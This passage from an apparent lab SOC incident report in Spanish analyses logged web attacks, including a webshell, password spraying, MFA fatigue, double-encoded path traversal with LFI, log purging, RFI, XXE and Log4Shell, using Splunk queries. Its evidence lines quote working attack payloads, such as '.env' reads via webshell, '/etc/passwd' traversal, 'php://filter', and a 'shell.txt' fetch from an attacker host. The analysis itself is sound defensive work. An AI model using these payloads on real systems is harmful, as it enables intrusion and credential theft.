| **Origen (IP / usuario / User-Agent)** | 203.0.113.77 / `marta` / Mozilla/5.0 |
| **Ventana temporal** | 09:24:01 – 09:24:31 UTC |
| **Técnica (MITRE ATT&CK)** | T1505.003 (Web Shell), T1105 (Ingress Tool Transfer), T1571 (Non-Standard Port) |

**Descripción e impacto.** El atacante inició sesión como `marta` desde 203.0.113.77 (la cuenta comprometida en INC-10 desde otra IP, por lo que probablemente se reutilizaron las credenciales robadas) y subió `avatar.php.jpg`, un fichero con doble extensión cuyo contenido empieza por `<?php`. Después lo usó como webshell para ejecutar `id`, `uname -a` y leer `.env` (1.422 bytes), y ordenó la descarga de `/tmp/m` desde su propio servidor con `wget` (respuesta de 0 bytes). Por último, el firewall **permitió una conexión saliente** de 10.10.20.15 a 203.0.113.77:4444, un puerto habitual de *reverse shells*; el log no muestra el contenido de esa conexión, por lo que la reverse shell es una inferencia muy probable y no un hecho observado.

**Consulta (SPL):**

```spl
index=soc_lab | `soc_base` | search "203.0.113.77"
| eval uri_dec=urldecode(uri)
| table _time svc src_ip dst dport uri_dec status bytes user event filename magic path severity
| sort 0 _time
```

**Evidencia literal:**

```text
2026-12-10T09:24:08Z app SECURITY source=203.0.113.77 event=SUSPICIOUS_UPLOAD filename="avatar.php.jpg" content_type=image/jpeg magic="<?php"
2026-12-10T09:24:19Z apache 10.10.20.15:443 203.0.113.77 "GET /uploads/avatars/avatar.php.jpg?c=cat%20..%2F..%2F..%2F.env HTTP/1.1" 200 1422 "-" "Mozilla/5.0"
2026-12-10T09:24:20Z app SECURITY source=203.0.113.77 event=WEBSHELL path=/uploads/avatars/avatar.php.jpg severity=CRITICAL
2026-12-10T09:24:31Z firewall ALLOW src=10.10.20.15 dst=203.0.113.77 proto=TCP dport=4444
```

<details>
<summary>Ver capturas de evidencia de INC-12 (2)</summary>

![INC-12 – Webshell](evidencias/INC-12.png)

![INC-12 – Cuenta marta usada desde dos IP](evidencias/INC-12_b.png)

</details>

### [INC-13] Password spraying y descarga masiva de reportes de `sofia`

| | |
|---|---|
| **Severidad** | Alta |
| **Servicio afectado** | Apache y Nginx (10.10.20.15:443, 10.10.20.16:443) |
| **Origen (IP / usuario / User-Agent)** | 198.51.100.141, 198.51.100.142, 198.51.100.143 / `sofia` / Mozilla/5.0 |
| **Ventana temporal** | 09:40:01 – 09:45:11 UTC |
| **Técnica (MITRE ATT&CK)** | T1110.003 (Password Spraying), T1078 (Valid Accounts), T1213 (Data from Information Repositories) |

**Descripción e impacto.** Tres IP se repartieron el ataque probando la misma contraseña (`password_hash_prefix=5f4dc`, coincidente con el prefijo del MD5 de la cadena `password`) contra **8 usuarios** (`laura`, `sofia`, `pedro`, `juan`, `maria`, `lucia`, `manuel`, `carlos`) a baja frecuencia: un intento cada 25 segundos, rotando entre las tres IP, para evadir los umbrales de bloqueo. Acertó con `sofia` desde 198.51.100.142 (09:40:27 UTC). A las 09:45:07 UTC ese origen descargó `/api/reports?from=2020-01-01&to=2026-12-31` (≈ 7 años de histórico): **2.481.200 bytes frente a una línea base de 9.121**, unas 272 veces lo habitual. A las 09:45:11 la aplicación registró una **sesión concurrente** de `sofia` desde su IP interna habitual (192.168.10.90) y la del atacante.

**Consulta (SPL):**

```spl
index=soc_lab | `soc_base` | search (event=ANOMALOUS_DOWNLOAD OR concurrent_session_from=* OR (src_ip="198.51.100.142" uri="/api/reports*"))
| eval baseline=tonumber(baseline), veces_sobre_baseline=round(bytes/baseline,0)
| table _time src_ip user uri bytes baseline veces_sobre_baseline concurrent_session_from event
```

**Evidencia literal:**

```text
2026-12-10T09:40:27Z app AUTH user=sofia source=198.51.100.142 result=SUCCESS method=password password_hash_prefix=5f4dc
2026-12-10T09:45:07Z nginx 10.10.20.16:443 198.51.100.142 "GET /api/reports?from=2020-01-01&to=2026-12-31 HTTP/1.1" 200 2481200 "-" "Mozilla/5.0"
2026-12-10T09:45:08Z app SECURITY source=198.51.100.142 user=sofia event=ANOMALOUS_DOWNLOAD bytes=2481200 baseline=9121
2026-12-10T09:45:11Z app AUTH user=sofia source=192.168.10.90 result=SUCCESS method=password concurrent_session_from=198.51.100.142
```

<details>
<summary>Ver capturas de evidencia de INC-13 (2)</summary>

![INC-13 – Password spraying](evidencias/INC-13.png)

![INC-13 – Resumen del password spraying](evidencias/INC-13_b.png)

</details>

### [INC-14] Fatiga MFA y acceso a la cuenta de `juan`

| | |
|---|---|
| **Severidad** | Alta |
| **Servicio afectado** | Aplicación web y Apache (10.10.20.15:443) |
| **Origen (IP / usuario / User-Agent)** | 203.0.113.199 / `juan` / Mozilla/5.0 |
| **Ventana temporal** | 09:47:01 – 09:47:57 UTC |
| **Técnica (MITRE ATT&CK)** | T1621 (Multi-Factor Authentication Request Generation), T1078 (Valid Accounts) |

**Descripción e impacto.** El atacante ya conocía la contraseña de `juan` (el login por contraseña fue correcto con `mfa=pending`; el origen de esa contraseña no consta en el log). Lanzó 8 notificaciones push de MFA en 48 segundos: 7 fueron denegadas y la octava, a las 09:47:49 UTC, **aprobada**, tras lo cual accedió a `/dashboard` y `/orders`.

**Consulta (SPL):**

```spl
index=soc_lab | `soc_base` | search src_ip="203.0.113.199" svc=app
| table _time user mfa result event push_requests window
| sort 0 _time
```

**Evidencia literal:**

```text
2026-12-10T09:47:01Z app AUTH user=juan source=203.0.113.199 result=SUCCESS method=password mfa=pending
2026-12-10T09:47:40Z app AUTH user=juan source=203.0.113.199 mfa=push result=DENIED
2026-12-10T09:47:49Z app AUTH user=juan source=203.0.113.199 mfa=push result=APPROVED
2026-12-10T09:47:51Z app ALERT user=juan source=203.0.113.199 event=MFA_FATIGUE push_requests=8 window=48s
```

<details>
<summary>Ver captura de evidencia de INC-14</summary>

![INC-14 – Fatiga MFA](evidencias/INC-14.png)

</details>

### [INC-15] Path traversal con doble codificación y Local File Inclusion (LFI)

| | |
|---|---|
| **Severidad** | Alta |
| **Servicio afectado** | Apache (10.10.20.15:443), endpoints `/download` y `/page` |
| **Origen (IP / usuario / User-Agent)** | 203.0.113.211 / N/A / curl/8.4.0 |
| **Ventana temporal** | 09:53:01 – 09:53:05 UTC |
| **Técnica (MITRE ATT&CK)** | T1190 (Exploit Public-Facing Application), T1005 (Data from Local System) |

**Descripción e impacto.** Con doble codificación (`%252e%252e%252f`) el atacante eludió el filtro que sí bloqueaba las variantes simples (ATT-02) y leyó `/etc/passwd` (HTTP 200, 2.210 bytes). Después extrajo el fichero de configuración `config` en Base64 mediante el *wrapper* `php://filter` (HTTP 200, 3.810 bytes). El intento posterior de inclusión remota fue bloqueado (ATT-12). La configuración suele contener credenciales, por lo que debe considerarse expuesta.

**Consulta (SPL):**

```spl
index=soc_lab | `soc_base` | search src_ip="203.0.113.211"
| eval uri_dec=urldecode(urldecode(uri))
| table _time svc uri_dec status bytes event parameter encoding wrapper action severity
| sort 0 _time
```

**Evidencia literal:**

```text
2026-12-10T09:53:01Z apache 10.10.20.15:443 203.0.113.211 "GET /download?file=%252e%252e%252f%252e%252e%252fetc%252fpasswd HTTP/1.1" 200 2210 "-" "curl/8.4.0"
2026-12-10T09:53:02Z app SECURITY source=203.0.113.211 event=PATH_TRAVERSAL encoding=double parameter=file severity=HIGH
2026-12-10T09:53:04Z apache 10.10.20.15:443 203.0.113.211 "GET /page?view=php%3A%2F%2Ffilter%2Fconvert.base64-encode%2Fresource%3Dconfig HTTP/1.1" 200 3810 "-" "curl/8.4.0"
2026-12-10T09:53:05Z app SECURITY source=203.0.113.211 event=LFI parameter=view wrapper=php://filter
```

<details>
<summary>Ver captura de evidencia de INC-15</summary>

![INC-15 – Path traversal y LFI](evidencias/INC-15.png)

</details>

### [INC-16] Purga de logs con la cuenta backdoor `support_svc`

| | |
|---|---|
| **Severidad** | Crítica |
| **Servicio afectado** | Aplicación web y Apache (10.10.20.15:443), `/admin/logs/purge` |
| **Origen (IP / usuario / User-Agent)** | 198.51.100.250 / `support_svc` / Mozilla/5.0 |
| **Ventana temporal** | 09:55:01 – 09:55:08 UTC |
| **Técnica (MITRE ATT&CK)** | T1070 (Indicator Removal), T1078 (Valid Accounts), T1136 (Create Account, persistencia creada en INC-05) |

**Descripción e impacto.** Veinte minutos después de que se creara `support_svc` desde 203.0.113.250 (INC-05), la cuenta se usó desde **otra IP** (198.51.100.250), lo que indica que el atacante, o su infraestructura, cambió de origen o que la cuenta se compartió. Con ella consultó `/admin/logs` y ejecutó `POST /admin/logs/purge` con éxito, borrando los registros del sistema. Con la auditoría ya deshabilitada desde las 09:34, la ocultación de huellas fue completa en la aplicación.

**Consulta (SPL):**

```spl
index=soc_lab | `soc_base` | search "support_svc" OR uri="/admin/users/create" OR uri="/admin/logs/purge" OR action=purge_logs
| table _time svc src_ip user role action result uri status
| sort 0 _time
```

**Evidencia literal:**

```text
2026-12-10T09:55:01Z app AUTH user=support_svc source=198.51.100.250 result=SUCCESS method=password
2026-12-10T09:55:07Z apache 10.10.20.15:443 198.51.100.250 "POST /admin/logs/purge HTTP/1.1" 200 312 "-" "Mozilla/5.0"
2026-12-10T09:55:08Z app ADMIN action=purge_logs user=support_svc source=198.51.100.250 result=SUCCESS
```

<details>
<summary>Ver captura de evidencia de INC-16</summary>

![INC-16 – Purga de logs](evidencias/INC-16.png)

</details>

### [INC-17] Fuerza bruta exitosa contra `administrator`

| | |
|---|---|
| **Severidad** | Alta |
| **Servicio afectado** | Nginx (10.10.20.16:443), `/login` |
| **Origen (IP / usuario / User-Agent)** | 203.0.113.120 / `administrator` / Mozilla/5.0 |
| **Ventana temporal** | 08:12:03 – 08:12:16 UTC |
| **Técnica (MITRE ATT&CK)** | T1110.001 (Password Guessing), T1078 (Valid Accounts) |

**Descripción e impacto.** Ráfaga de intentos automatizados (uno por segundo, 9 respuestas HTTP 401; la alerta de la aplicación contabiliza 10 fallos) contra `administrator`, que terminó con un login correcto a las 08:12:15 UTC. La alerta `BRUTE_FORCE` se generó, pero no hubo bloqueo. El log no muestra actividad posterior con esa cuenta, así que el impacto concreto debe confirmarse con los registros de la aplicación.

**Consulta (SPL):**

```spl
index=soc_lab | `soc_base` | search src_ip="203.0.113.120"
| table _time svc uri status user result reason event threshold failures window
| sort 0 _time
```

**Evidencia literal:**

```text
2026-12-10T08:12:13Z nginx 10.10.20.16:443 203.0.113.120 "POST /login HTTP/1.1" 401 812 "-" "Mozilla/5.0"
2026-12-10T08:12:14Z nginx 10.10.20.16:443 203.0.113.120 "POST /login HTTP/1.1" 200 5210 "-" "Mozilla/5.0"
2026-12-10T08:12:15Z app AUTH user=administrator source=203.0.113.120 result=SUCCESS method=password
2026-12-10T08:12:16Z app ALERT source=203.0.113.120 event=BRUTE_FORCE threshold=10 failures=10 window=60s
```

<details>
<summary>Ver captura de evidencia de INC-17</summary>

![INC-17 – Fuerza bruta contra administrator](evidencias/INC-17.png)

</details>

### [INC-18] Fuerza bruta exitosa contra `guest` y uso posterior de la cuenta

| | |
|---|---|
| **Severidad** | Media |
| **Servicio afectado** | Apache (10.10.20.15:443), `/login` |
| **Origen (IP / usuario / User-Agent)** | 203.0.113.170 / `guest` / python-requests/2.31 |
| **Ventana temporal** | 08:21:01 – 08:21:11 UTC (acceso inicial); 09:38:01 – 09:38:18 UTC (uso posterior) |
| **Técnica (MITRE ATT&CK)** | T1110.001 (Password Guessing), T1078 (Valid Accounts) |

**Descripción e impacto.** Siete respuestas HTTP 401 consecutivas en 7 segundos (la alerta de la aplicación contabiliza 8 fallos) y un login correcto como `guest` a las 08:21:11 UTC. Es el acceso inicial del atacante que, 77 minutos después, enumeró 8 pedidos ajenos (`/api/orders/10040..10047`) con la misma cuenta (INC-04). La cuenta `guest` no debería existir en producción o debería carecer de contraseña predecible y de acceso a la API de pedidos.

**Consulta (SPL):**

```spl
index=soc_lab | `soc_base` | search src_ip="203.0.113.170"
| table _time svc uri status user result event failures window resource ids owner_mismatch
| sort 0 _time
```

**Evidencia literal:**

```text
2026-12-10T08:21:09Z app ALERT source=203.0.113.170 event=BRUTE_FORCE failures=8 window=10s
2026-12-10T08:21:10Z apache 10.10.20.15:443 203.0.113.170 "POST /login HTTP/1.1" 200 5210 "-" "python-requests/2.31"
2026-12-10T08:21:11Z app AUTH user=guest source=203.0.113.170 result=SUCCESS method=password
2026-12-10T09:38:18Z app SECURITY source=203.0.113.170 user=guest event=POSSIBLE_BOLA resource=orders ids=10040-10047 owner_mismatch=8
```

<details>
<summary>Ver captura de evidencia de INC-18</summary>

![INC-18 – Fuerza bruta contra guest](evidencias/INC-18.png)

</details>

### [INC-19] Exposición de `/api/users` sin autenticación aparente

| | |
|---|---|
| **Severidad** | Media |
| **Servicio afectado** | Apache (10.10.20.15:443), endpoint `/api/users` |
| **Origen (IP / User-Agent)** | 203.0.113.101 (gobuster/3.6, dirsearch/0.4), 203.0.113.90 (Nmap Scripting Engine) |
| **Ventana temporal** | 08:09:10 – 08:53:02 UTC |
| **Técnica (MITRE ATT&CK)** | T1087 (Account Discovery); CWE-306 (Missing Authentication); OWASP API2:2023 |

**Descripción e impacto.** Los escáneres automatizados de ATT-03 recibieron **HTTP 200 con 8.122–8.231 bytes** al pedir `/api/users`, sin que el log muestre ningún inicio de sesión previo de esos orígenes. El tamaño es coherente con un listado de usuarios (el mismo que obtuvo el atacante autenticado en INC-09). Es un hallazgo derivado del análisis de los escaneos: aunque los escáneres solo "enumeraban rutas", esa ruta devolvió datos. El contenido real de la respuesta no es visible en el log. La consulta devuelve además dos accesos con otro contexto: 192.168.10.120 (INC-04) y 198.51.100.31 (INC-09, con el token robado); los tres restantes (203.0.113.101 con gobuster y dirsearch, y 203.0.113.90 con Nmap) son los escáneres.

**Consulta (SPL):**

```spl
index=soc_lab | `soc_base` | search svc IN (apache,nginx) uri="/api/users" status=200
| stats count, values(bytes) as bytes by src_ip, user_agent
```

**Evidencia literal:**

```text
2026-12-10T08:09:10Z apache 10.10.20.15:443 203.0.113.101 "GET /api/users HTTP/1.1" 200 8231 "-" "gobuster/3.6"
2026-12-10T08:46:02Z apache 10.10.20.15:443 203.0.113.90 "GET /api/users HTTP/1.1" 200 8122 "-" "Nmap Scripting Engine"
2026-12-10T08:53:02Z apache 10.10.20.15:443 203.0.113.101 "GET /api/users HTTP/1.1" 200 8231 "-" "dirsearch/0.4"
```

<details>
<summary>Ver captura de evidencia de INC-19</summary>

![INC-19 – /api/users expuesto](evidencias/INC-19.png)

</details>

---

## 3.2 Intentos fallidos, bloqueados o sin impacto confirmado

### [ATT-01] Sondeo de archivos sensibles y paneles administrativos

| | |
|---|---|
| **Estado** | Bloqueado |
| **Servicio objetivo** | Apache (10.10.20.15:443) |
| **Origen (IP / User-Agent)** | 203.0.113.41, 203.0.113.220 / curl/8.4.0 |
| **Ventana temporal** | 08:03:02 – 08:51:04 UTC |

**Justificación de ausencia de impacto.** Todas las peticiones a rutas sensibles (`/.git/HEAD`, `/.git/config`, `/.env`, `/backup.zip`, `/config.php.bak`, `/admin`, `/etc/passwd`, `/proc/self/environ`) devolvieron HTTP 403 o 404; la aplicación las registró como `SENSITIVE_FILE_PROBE`.

**Consulta (SPL):**

```spl
index=soc_lab | `soc_base` | search src_ip IN ("203.0.113.41","203.0.113.220") (status IN (403,404) OR event=SENSITIVE_FILE_PROBE)
| stats values(uri) as rutas_sondeadas, values(status) as codigos, count by src_ip
```

**Evidencia literal:**

```text
2026-12-10T08:03:05Z apache 10.10.20.15:443 203.0.113.41 "GET /.env HTTP/1.1" 403 611 "-" "curl/8.4.0"
2026-12-10T08:29:05Z app SECURITY source=203.0.113.220 event=SENSITIVE_FILE_PROBE
```

<details>
<summary>Ver captura de evidencia de ATT-01</summary>

![ATT-01 – Sondeo de archivos sensibles](evidencias/ATT-01.png)

</details>

### [ATT-02] Path traversal simple y URL-encoded bloqueado

| | |
|---|---|
| **Estado** | Bloqueado |
| **Servicio objetivo** | Apache (10.10.20.15:443) |
| **Origen (IP / User-Agent)** | 203.0.113.71, 203.0.113.150 / curl/8.4.0, python-requests/2.31 |
| **Ventana temporal** | 08:06:01 – 08:43:04 UTC |

**Justificación de ausencia de impacto.** El servidor rechazó todas las variantes (`../` y `..%2f`) con HTTP 400 o 403. **Nota:** la variante con doble codificación (`%252e`) sí funcionó más tarde contra el mismo endpoint (INC-15), por lo que el filtro solo cubría codificaciones simples.

**Consulta (SPL):**

```spl
index=soc_lab | `soc_base` | search src_ip IN ("203.0.113.71","203.0.113.150") svc=apache
| eval uri_dec=urldecode(uri)
| table _time src_ip uri_dec status user_agent
| sort 0 _time
```

**Evidencia literal:**

```text
2026-12-10T08:06:02Z apache 10.10.20.15:443 203.0.113.71 "GET /..%2f..%2f..%2fetc%2fpasswd HTTP/1.1" 403 611 "-" "curl/8.4.0"
2026-12-10T08:17:04Z apache 10.10.20.15:443 203.0.113.150 "GET /download?file=..%2f..%2f..%2f..%2fetc%2fshadow HTTP/1.1" 403 611 "-" "python-requests/2.31"
```

<details>
<summary>Ver captura de evidencia de ATT-02</summary>

![ATT-02 – Path traversal bloqueado](evidencias/ATT-02.png)

</details>

### [ATT-03] Escaneo automatizado de directorios y vulnerabilidades

| | |
|---|---|
| **Estado** | Sin impacto propio; derivó en INC-19 |
| **Servicio objetivo** | Apache y Nginx |
| **Origen (IP / User-Agent)** | 203.0.113.90 (Nmap Scripting Engine), 203.0.113.101 (gobuster/3.6 y dirsearch/0.4), 203.0.113.141 (masscan), 203.0.113.180 (Nikto/2.5.0), 203.0.113.210 (Gobuster/3.6) |
| **Ventana temporal** | 08:08:01 – 08:53:04 UTC |

**Justificación de ausencia de impacto.** Los escáneres recibieron HTTP 403 o 404 en las rutas restringidas (`/admin`, `/backup`, `/server-status`, `/wp-login.php`, `/actuator/env`...) y no explotaron ninguna vulnerabilidad. **Excepción:** `/api`, `/api/v1` y sobre todo `/api/users` respondieron HTTP 200 a los escáneres; esto se trata como hallazgo propio en INC-19.

**Consulta (SPL):**

```spl
index=soc_lab | `soc_base` | search user_agent IN ("*Nmap*","*gobuster*","*masscan*","*Nikto*","*dirsearch*")
| stats count by src_ip, user_agent, status
```

**Evidencia literal:**

```text
2026-12-10T08:15:01Z apache 10.10.20.15:443 203.0.113.141 "GET /wp-login.php HTTP/1.1" 404 721 "-" "masscan"
2026-12-10T08:22:03Z nginx 10.10.20.16:443 203.0.113.180 "GET /server-status HTTP/1.1" 403 611 "-" "Nikto/2.5.0"
```

<details>
<summary>Ver capturas de evidencia de ATT-03 (2)</summary>

![ATT-03 – Escaneos automatizados](evidencias/ATT-03.png)

![ATT-03 – Rutas con HTTP 200 (origen de INC-19)](evidencias/ATT-03_b.png)

</details>

### [ATT-04] Sondeo de métodos HTTP peligrosos

| | |
|---|---|
| **Estado** | Bloqueado |
| **Servicio objetivo** | Apache (10.10.20.15:443) |
| **Origen (IP / User-Agent)** | 203.0.113.160 / curl/8.4.0 |
| **Ventana temporal** | 08:19:01 – 08:19:06 UTC |

**Justificación de ausencia de impacto.** `TRACE`, `PUT` y `DELETE` devolvieron HTTP 405 (Method Not Allowed). La única petición con éxito fue `OPTIONS /`, que solo revela los métodos permitidos.

**Consulta (SPL):**

```spl
index=soc_lab | `soc_base` | search src_ip="203.0.113.160"
| table _time svc http_method uri status event method
| sort 0 _time
```

**Evidencia literal:**

```text
2026-12-10T08:19:02Z apache 10.10.20.15:443 203.0.113.160 "TRACE / HTTP/1.1" 405 521 "-" "curl/8.4.0"
2026-12-10T08:19:05Z apache 10.10.20.15:443 203.0.113.160 "PUT /test.txt HTTP/1.1" 405 521 "-" "curl/8.4.0"
```

<details>
<summary>Ver captura de evidencia de ATT-04</summary>

![ATT-04 – Métodos HTTP peligrosos](evidencias/ATT-04.png)

</details>

### [ATT-05] Fuerza bruta contra Apache detenida por *rate limit*

| | |
|---|---|
| **Estado** | Bloqueado (solo en Apache) |
| **Servicio objetivo** | Apache (10.10.20.15:443) |
| **Origen (IP / User-Agent)** | 203.0.113.250 / Hydra |
| **Ventana temporal** | 08:45:01 – 08:58:05 UTC |

**Justificación de ausencia de impacto.** Tras 5 fallos en 5 segundos, el control de tasa bloqueó la IP con HTTP 429 (`reason=rate_limit`), y siguió bloqueándola a las 08:58. **Observación importante:** la misma IP, con la misma herramienta, había tenido éxito contra Nginx 11 minutos antes (INC-05), donde no existe ese control. El *rate limiting* es inconsistente entre servicios.

**Consulta (SPL):**

```spl
index=soc_lab | `soc_base` | search src_ip="203.0.113.250" uri="/login"
| stats count by svc, status
```

**Evidencia literal:**

```text
2026-12-10T08:45:08Z apache 10.10.20.15:443 203.0.113.250 "POST /login HTTP/1.1" 429 401 "-" "Hydra"
2026-12-10T08:45:09Z app AUTH source=203.0.113.250 result=BLOCKED reason=rate_limit
```

<details>
<summary>Ver capturas de evidencia de ATT-05 (2)</summary>

![ATT-05 – Rate limit en Apache](evidencias/ATT-05.png)

![ATT-05 – Línea temporal con los bloqueos 429](evidencias/ATT-05_b.png)

</details>

### [ATT-06] Intentos de explotación Log4Shell (CVE-2021-44228) y Shellshock (CVE-2014-6271)

| | |
|---|---|
| **Estado** | Sin impacto observado |
| **Servicio objetivo** | Apache y Nginx |
| **Origen (IP / User-Agent)** | 198.51.100.23 (`${jndi:ldap://...}`, incluida una variante ofuscada), 203.0.113.33 (`() { :; };...`) |
| **Ventana temporal** | 09:05:01 – 09:06:32 UTC |

**Justificación de ausencia de impacto.** La aplicación detectó los payloads en la cabecera User-Agent (`LOG4SHELL`, `SHELLSHOCK`). Las rutas `/cgi-bin/` devolvieron 404 y **no existe ninguna conexión saliente hacia 198.51.100.23** en el log del firewall (que solo contiene los DROP de ATT-08 y un ALLOW al puerto 4444, ver INC-12). Nota: las peticiones con payload Log4Shell sí fueron atendidas con HTTP 200, de modo que la conclusión se apoya en la ausencia de tráfico saliente y no en un bloqueo.

**Consulta (SPL):**

```spl
index=soc_lab | `soc_base` | search event IN ("LOG4SHELL","SHELLSHOCK")
| table _time src_ip event field pattern obfuscated
```

**Evidencia literal:**

```text
2026-12-10T09:05:02Z app SECURITY source=198.51.100.23 event=LOG4SHELL field=user_agent pattern="${jndi:ldap"
2026-12-10T09:06:32Z app SECURITY source=203.0.113.33 event=SHELLSHOCK field=user_agent
```

<details>
<summary>Ver capturas de evidencia de ATT-06 (2)</summary>

![ATT-06 – Log4Shell y Shellshock](evidencias/ATT-06.png)

![ATT-06 – Sin tráfico del firewall hacia 198.51.100.23](evidencias/ATT-06_b.png)

</details>

### [ATT-07] Intentos de XXE y deserialización insegura Java

| | |
|---|---|
| **Estado** | **Resultado no concluyente** |
| **Servicio objetivo** | Nginx (10.10.20.16:443), `/api/import` y `/api/session/restore` |
| **Origen (IP / User-Agent)** | 203.0.113.55 / Mozilla/5.0 |
| **Ventana temporal** | 09:12:01 – 09:12:11 UTC |

**Justificación.** El segundo intento de XXE (con DTD externo `evil.dtd`) y la deserialización (`rO0AB`) provocaron errores HTTP 500 sin tráfico saliente observado. Sin embargo, **la primera petición XXE (`file:///etc/passwd`) devolvió HTTP 200 con 612 bytes**, por lo que no puede descartarse una lectura de ficheros. Recomendación: revisar los logs de la aplicación y, si no se puede descartar, reclasificar como ataque confirmado.

**Consulta (SPL):**

```spl
index=soc_lab | `soc_base` | search src_ip="203.0.113.55"
| table _time svc uri status bytes event endpoint pattern severity
| sort 0 _time
```

**Evidencia literal:**

```text
2026-12-10T09:12:01Z nginx 10.10.20.16:443 203.0.113.55 "POST /api/import HTTP/1.1" 200 612 "-" "Mozilla/5.0"
2026-12-10T09:12:02Z app SECURITY source=203.0.113.55 event=XXE endpoint=/api/import pattern="<!ENTITY xxe SYSTEM 'file:///etc/passwd'>"
2026-12-10T09:12:05Z nginx 10.10.20.16:443 203.0.113.55 "POST /api/import HTTP/1.1" 500 921 "-" "Mozilla/5.0"
2026-12-10T09:12:11Z app SECURITY source=203.0.113.55 event=INSECURE_DESERIALIZATION endpoint=/api/session/restore pattern="rO0AB"
```

<details>
<summary>Ver captura de evidencia de ATT-07</summary>

![ATT-07 – XXE y deserialización](evidencias/ATT-07.png)

</details>

### [ATT-08] Escaneo de puertos TCP bloqueado por el firewall

| | |
|---|---|
| **Estado** | Bloqueado |
| **Servicio objetivo** | Firewall / host 10.10.20.15 |
| **Origen (IP)** | 198.51.100.88 |
| **Ventana temporal** | 09:20:01 – 09:20:18 UTC |

**Justificación de ausencia de impacto.** Los 16 paquetes dirigidos a puertos críticos (21, 22, 23, 25, 53, 110, 139, 445, 1433, 3306, 3389, 5432, 6379, 8080, 9200 y 27017) fueron descartados (`DROP`).

**Consulta (SPL):**

```spl
index=soc_lab | `soc_base` | search svc=firewall src_ip="198.51.100.88"
| rex "^\S+\s+firewall\s+(?<fw_action>\w+)"
| stats count as paquetes, values(dport) as puertos by fw_action, src_ip, dst
```

**Evidencia literal:**

```text
2026-12-10T09:20:01Z firewall DROP src=198.51.100.88 dst=10.10.20.15 proto=TCP dport=21
2026-12-10T09:20:18Z app ALERT source=198.51.100.88 event=PORT_SCAN ports=16 window=16s
```

<details>
<summary>Ver captura de evidencia de ATT-08</summary>

![ATT-08 – Escaneo de puertos](evidencias/ATT-08.png)

</details>

### [ATT-09] Manipulación de tokens JWT rechazada

| | |
|---|---|
| **Estado** | Bloqueado |
| **Servicio objetivo** | Nginx (10.10.20.16:443), `/api/admin/stats` |
| **Origen (IP / User-Agent)** | 203.0.113.88 / Mozilla/5.0 |
| **Ventana temporal** | 09:27:01 – 09:27:08 UTC |

**Justificación de ausencia de impacto.** Los tokens con `alg=none`, con *path traversal* en `kid` y los expirados fueron rechazados con HTTP 401.

**Consulta (SPL):**

```spl
index=soc_lab | `soc_base` | search event=JWT_INVALID
| table _time src_ip event reason kid
```

**Evidencia literal:**

```text
2026-12-10T09:27:02Z app SECURITY source=203.0.113.88 event=JWT_INVALID reason=alg_none
2026-12-10T09:27:05Z app SECURITY source=203.0.113.88 event=JWT_INVALID reason=signature_mismatch kid="../../dev/null"
```

<details>
<summary>Ver captura de evidencia de ATT-09</summary>

![ATT-09 – JWT manipulado](evidencias/ATT-09.png)

</details>

### [ATT-10] Open redirect (funcional) e inyección CRLF (bloqueada)

| | |
|---|---|
| **Estado** | CRLF bloqueado; **el open redirect es explotable** |
| **Servicio objetivo** | Apache (10.10.20.15:443), `/redirect?url=` |
| **Origen (IP / User-Agent)** | 203.0.113.99 / Mozilla/5.0 |
| **Ventana temporal** | 09:29:01 – 09:29:07 UTC |

**Justificación.** La inyección de cabeceras (`%0D%0ASet-Cookie`) fue bloqueada con HTTP 400. Las redirecciones a dominios externos (`payesw-login.example.net` y `//evil.example.org`) respondieron HTTP 302, es decir, **la vulnerabilidad de open redirect existe**, aunque no hay evidencia de víctimas. El dominio con nombre similar a un servicio de pagos sugiere preparación de phishing (inferencia).

**Consulta (SPL):**

```spl
index=soc_lab | `soc_base` | search src_ip="203.0.113.99"
| eval uri_dec=urldecode(uri)
| table _time svc uri_dec status event parameter target
| sort 0 _time
```

**Evidencia literal:**

```text
2026-12-10T09:29:02Z app SECURITY source=203.0.113.99 event=OPEN_REDIRECT parameter=url target=payesw-login.example.net
2026-12-10T09:29:06Z apache 10.10.20.15:443 203.0.113.99 "GET /redirect?url=%2Fhome%0D%0ASet-Cookie%3Asession%3Dattacker HTTP/1.1" 400 312 "-" "Mozilla/5.0"
2026-12-10T09:29:07Z app SECURITY source=203.0.113.99 event=CRLF_INJECTION parameter=url
```

<details>
<summary>Ver captura de evidencia de ATT-10</summary>

![ATT-10 – Open redirect y CRLF](evidencias/ATT-10.png)

</details>

### [ATT-11] Ráfaga de peticiones / *scraping* mitigado

| | |
|---|---|
| **Estado** | Mitigado |
| **Servicio objetivo** | Nginx (10.10.20.16:443), `/search?q=a` |
| **Origen (IP / User-Agent)** | 198.51.100.120 / Go-http-client/1.1 |
| **Ventana temporal** | 09:31:01 – 09:31:13 UTC |

**Justificación de ausencia de impacto.** Tras 24 peticiones respondidas con HTTP 200 en 8 segundos, el sistema aplicó limitación (`action=THROTTLE`) y las 12 siguientes recibieron HTTP 429 (36 peticiones en total en 12 segundos).

**Consulta (SPL):**

```spl
index=soc_lab | `soc_base` | search src_ip="198.51.100.120" svc=nginx
| stats count by status, user_agent
```

**Evidencia literal:**

```text
2026-12-10T09:31:09Z nginx 10.10.20.16:443 198.51.100.120 "GET /search?q=a HTTP/1.1" 429 401 "-" "Go-http-client/1.1"
2026-12-10T09:31:13Z app ALERT source=198.51.100.120 event=RATE_LIMIT requests=36 window=12s action=THROTTLE
```

<details>
<summary>Ver captura de evidencia de ATT-11</summary>

![ATT-11 – Rate limit en Nginx](evidencias/ATT-11.png)

</details>

### [ATT-12] Intento de Remote File Inclusion (RFI) bloqueado

| | |
|---|---|
| **Estado** | Bloqueado |
| **Servicio objetivo** | Apache (10.10.20.15:443), `/page?view=` |
| **Origen (IP / User-Agent)** | 203.0.113.211 / curl/8.4.0 |
| **Ventana temporal** | 09:53:07 – 09:53:08 UTC |

**Justificación de ausencia de impacto.** La inclusión remota de `http://203.0.113.211/shell.txt` fue bloqueada con HTTP 403 (`action=BLOCKED`), aunque el mismo atacante había logrado antes la lectura local de ficheros (INC-15).

**Consulta (SPL):**

```spl
index=soc_lab | `soc_base` | search src_ip="203.0.113.211" (event=RFI OR status=403)
| eval uri_dec=urldecode(uri)
| table _time svc uri_dec status event parameter action
| sort 0 _time
```

**Evidencia literal:**

```text
2026-12-10T09:53:07Z apache 10.10.20.15:443 203.0.113.211 "GET /page?view=http%3A%2F%2F203.0.113.211%2Fshell.txt HTTP/1.1" 403 611 "-" "curl/8.4.0"
2026-12-10T09:53:08Z app SECURITY source=203.0.113.211 event=RFI parameter=view action=BLOCKED
```

<details>
<summary>Ver captura de evidencia de ATT-12</summary>

